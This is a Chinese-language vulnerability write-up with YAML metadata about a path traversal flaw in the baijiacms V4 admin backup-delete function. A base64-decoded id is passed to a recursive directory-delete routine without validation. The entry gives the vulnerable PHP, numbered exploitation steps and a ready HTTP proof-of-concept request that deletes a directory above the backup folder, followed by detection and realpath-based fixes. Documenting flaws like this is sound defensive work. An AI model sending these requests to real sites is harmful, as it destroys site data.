---
id: web-generic-file-inclusion-baijiacms-database-backup-delete-base64-rmdirs
title: baijiacms 备份删除 op=delete 把 Base64 解码后的 id 拼进 config/data_backup/：is_dir 后 rmdirs 递归删除任意目录
type: scenario
domain: web
path: web/generic/file-inclusion
technique: baijiacms-database-backup-delete-base64-path-traversal-rmdirs
aliases:
- baijiacms 任意目录删除
- database op=delete
- base64 id 目录穿越
- rmdirs 递归删除
- 备份删除穿越
tags:
- php
- baijiacms
- file-delete
- arbitrary-directory-deletion
- path-traversal
- base64
- rmdirs
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V856
  verified_at: '2026-11-16T11:25:37+08:00'
  notes: 已对照原文全文与截图核对：database.php op=delete 的 base64_decode(id)→is_dir→rmdirs 删除链与 PoC（Li4vLi4vc3A0YzFvdXM= 递归删除站点根 sp4c1ous 目录）一致；rmdirs 跳过 qrcode、cache 目录特殊处理描述正确；已修正还原分支可导入任意 SQL 的过度表述（原文未验证）；仅适用于管理员且目标 must be is_dir
---

## 一句话结论

baijiacms 后台「备份与还原」的删除分支把 GET 参数 `id` 直接 `base64_decode` 后拼到 `WEB_ROOT.'/config/data_backup/'` 上，仅用 `is_dir()` 判断存在就调用递归删除函数 `rmdirs()`；把 `id` 设为 `base64('../../sp4c1ous')`，即可递归删除站点根目录下的任意目录（目录内所有文件一并删除）。

## 原理

- **入口与解码**（system/manager/class/web/database.php，删除分支）：

  ```php
  if ($operation == 'delete') {
      $d = base64_decode($_GPC['id']);
      $path = WEB_ROOT . '/config/data_backup/';
      if (is_dir($path . $d)) {
          rmdirs($path . $d);
          message('备份删除成功！', ..., 'success');
      }
  }
  ```

  `id` 没有经过任何路径校验，只做 Base64 解码；Base64 只是编码不是过滤，`../../` 原样保留。`$path.$d` 为 `WEB_ROOT/config/data_backup/../../sp4c1ous`，操作系统按路径语义解析为 `WEB_ROOT/sp4c1ous`，`is_dir()` 为真即进入删除。
- **递归删除函数**（includes/baijiacms/common.inc.php 的 `rmdirs`）：

  ```php
  function rmdirs($path = '', $isdir = false) {
      if (is_dir($path)) {
          $file_list = scandir($path);
          foreach ($file_list as $file) {
              if ($file != '.' && $file != '..') {
                  if ($file != 'qrcode') {
                      rmdirs($path . '/' . $file, true);
                  }
              }
          }
          if ($path != WEB_ROOT . '/cache/') {
              @rmdir($path);
          }
      } else {
          @unlink($path);
      }
  }
  ```

  对目录先递归删掉全部子项再 `rmdir`，因此删除能力覆盖目录树内的所有文件与子目录（名为 `qrcode` 的子目录会被跳过，`cache/` 目录本身保留但内容仍被清空）。
- **为什么只能删目录**：调用点先用 `is_dir()` 过滤，目标必须是目录；因此这条链删除的是「任意目录及其全部内容」，不能直接删单个文件，但与任意文件删除同样具有破坏性，并可删除安装目录、数据备份目录、上传目录等关键目录。
- 危害成立的原因与普通路径穿越删文件一致：路径拼接没有前缀校验，`..` 可把删除范围扩展到 Web 根乃至其上级；后台功能本应只允许删除 `config/data_backup/` 内的备份目录。

## 触发条件

- 目标为 baijiacms V4，攻击者已登录后台管理员/店主账号（`mod=site&act=manager&do=database` 属于 manager 模块）。
- Web 进程对目标目录及其内容有删除权限。
- 目标路径按 `..` 解析后必须是已存在的目录（`is_dir` 为真），否则不执行删除。
- 备份与还原页面可访问（默认后台功能）。

## 利用步骤

1. 登录后台，进入「系统管理 → 备份与还原」，点击任意一次备份右侧的「删除」并抓包：

   ```http
   GET /baijiacms4/index.php?mod=site&act=manager&do=database&op=delete&id=<base64>&&beid=2 HTTP/1.1
   ```

2. 将 `id` 替换为目标的 Base64 编码相对路径。例如删除站点根目录下的 `sp4c1ous` 目录：`base64('../../sp4c1ous')` = `Li4vLi4vc3A0YzFvdXM=`。
3. 发送请求，页面返回「备份删除成功！」；目标目录及其全部内容被递归删除。
4. 按需调整 `../` 层级：`../` 指向 `config/`，`../../` 指向站点根，更多 `../` 可指向站点上级目录。

## PoC

```http
GET /baijiacms4/index.php?mod=site&act=manager&do=database&op=delete&id=Li4vLi4vc3A0YzFvdXM=&beid=2 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

（返回「备份删除成功！」页面，站点根目录 sp4c1ous 及其内容被递归删除）
```

```text
id 解码：Li4vLi4vc3A0YzFvdXM= -> ../../sp4c1ous
拼接路径：WEB_ROOT/config/data_backup/../../sp4c1ous -> WEB_ROOT/sp4c1ous
```

## 变体与关联

- 同一文件中的「还原」分支同样 `$r = base64_decode($_GPC['id'])`，用 `is_dir($path . $r)` 选目录、以 `$ds[$r]` 取备份描述（`bakdir`/`volume`）后 `file_get_contents($path . $row['bakdir'] . "/baijiacms-{$i}.sql")` 并批量导入；id 的穿越只能改变所选目录，SQL 文件名来自备份描述数组 `$ds`，原文未验证能否借穿越导入任意 SQL 文件。
- 与同 CMS 的 `file_delete` 任意文件删除（[[web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink]]）互补：前者删单文件，本处删任意目录树。
- 通用审计要点：所有 `base64_decode($_GET/…POST…)` 结果都不是安全输入，必须按路径处理；检查 `is_dir` 后的递归删除是否做 `realpath` 前缀校验。
- 同类案例：[[web-generic-file-inclusion-bosscms-backup-delete-id-traversal-unlink]]、[[web-generic-file-inclusion-muyucms-admin-three-endpoints-arbitrary-delete]]。

## 检测与防御

- 检测：`do=database&op=delete` 的 `id` 参数 Base64 解码后出现 `../`；删除成功提示与备份列表不匹配；站点目录异常消失。
- 防御：`id` 先 `base64_decode` 再与 `realpath(config/data_backup)` 比较前缀，仅允许删除该目录下的直接子目录；备份目录与站点目录权限隔离；后台操作加二次确认与操作日志。
